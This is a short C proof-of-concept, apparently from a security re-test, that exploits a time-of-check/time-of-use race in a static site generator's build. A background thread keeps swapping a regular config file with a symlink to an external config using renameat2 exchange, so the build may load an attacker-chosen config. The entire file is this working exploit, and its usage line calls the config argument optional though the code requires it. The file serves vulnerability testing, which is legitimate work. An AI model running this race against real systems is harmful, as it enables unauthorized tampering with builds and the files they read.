#define _GNU_SOURCE
#include <fcntl.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <unistd.h>

/* Cycle 9 final re-attack PoC: racer for the SSG-07 TOCTOU window.
   Usage: racer_ex SSG_BIN DIR A B OUTPUT [CONFIG_NAME]
   While the build runs, a thread repeatedly exchanges A and B with
   renameat2(RENAME_EXCHANGE); one is a regular config, the other a symlink
   to an external config. */
static atomic_int stop = 0;
static const char *a, *b;

static void *race(void *arg) {
    (void)arg;
    while (!stop) syscall(SYS_renameat2, AT_FDCWD, a, AT_FDCWD, b, 2);
    return 0;
}

int main(int argc, char **argv) {
    if (argc < 7) return 2;
    const char *ssg = argv[1];
    a = argv[3];
    b = argv[4];
    pthread_t t;
    pthread_create(&t, 0, race, 0);
    unlink(argv[5]);
    pid_t p = fork();
    if (p == 0) {
        if (chdir(argv[2]) != 0) _exit(126);
        int fd = open("/dev/null", O_WRONLY);
        dup2(fd, 1);
        dup2(fd, 2);
        if (argc >= 7) {
            execl(ssg, ssg, "build", "--config", argv[6], "--no-incremental",
                  "--quiet", (char *)0);
        } else {
            execl(ssg, ssg, "build", "--no-incremental", "--quiet", (char *)0);
        }
        _exit(127);
    }
    int st = 0;
    waitpid(p, &st, 0);
    stop = 1;
    pthread_join(t, 0);
    return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}
